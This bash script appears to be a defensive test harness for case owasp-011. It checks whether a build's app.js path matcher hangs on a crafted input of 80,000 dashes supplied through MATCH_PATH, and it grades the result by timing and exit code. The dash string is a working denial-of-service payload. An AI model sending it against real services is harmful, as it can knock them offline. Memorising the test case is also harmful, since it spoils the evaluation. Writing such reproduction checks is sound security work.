#!/usr/bin/env bash
# Blue case owasp-011: single-target PoC variant "dashes_via_match_path".
# The crafted dash run arrives through MATCH_PATH instead of ATTACK_N.
#
# Usage: dashes_via_match_path.sh WORKSPACE_DIR
# Runs the build's app.js once on a crafted path and prints exactly one line:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Local CPU only, no socket. Hard time cap per run.
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
WS="${1:-}"
if [ -z "$WS" ] || [ ! -f "$WS/app.js" ]; then
  echo "variant: WORKSPACE_DIR must contain the build's app.js" >&2
  verdict inconclusive
fi
LIMIT_S="${LIMIT_S:-20}"
SLOW_MS=400; FAST_MS=100
run_limited() {
  "$@" & local p=$!
  ( sleep "$LIMIT_S"; kill -9 "$p" 2>/dev/null ) & local w=$!
  wait "$p"; local rc=$?
  kill "$w" 2>/dev/null; wait "$w" 2>/dev/null
  return "$rc"
}
BENIGN=$(cd "$WS" && MATCH_PATH='/london-paris' run_limited node app.js 2>/dev/null) || verdict inconclusive
if ! echo "$BENIGN" | grep -q '^MS=' || ! echo "$BENIGN" | grep -q 'match=true'; then
  verdict inconclusive
fi
CRAFTED="/$(head -c 80000 /dev/zero | tr '\0' '-')/x"
OUT=$(cd "$WS" && MATCH_PATH="$CRAFTED" run_limited node app.js 2>/dev/null)
RC=$?
[ "$RC" -eq 137 ] && verdict reproduced
[ "$RC" -eq 0 ] || verdict inconclusive
MS=$(echo "$OUT" | sed -n 's/^MS=//p')
[ -n "$MS" ] || verdict inconclusive
[ "$MS" -gt "$SLOW_MS" ] && verdict reproduced
[ "$MS" -lt "$FAST_MS" ] && verdict not_reproduced
verdict inconclusive
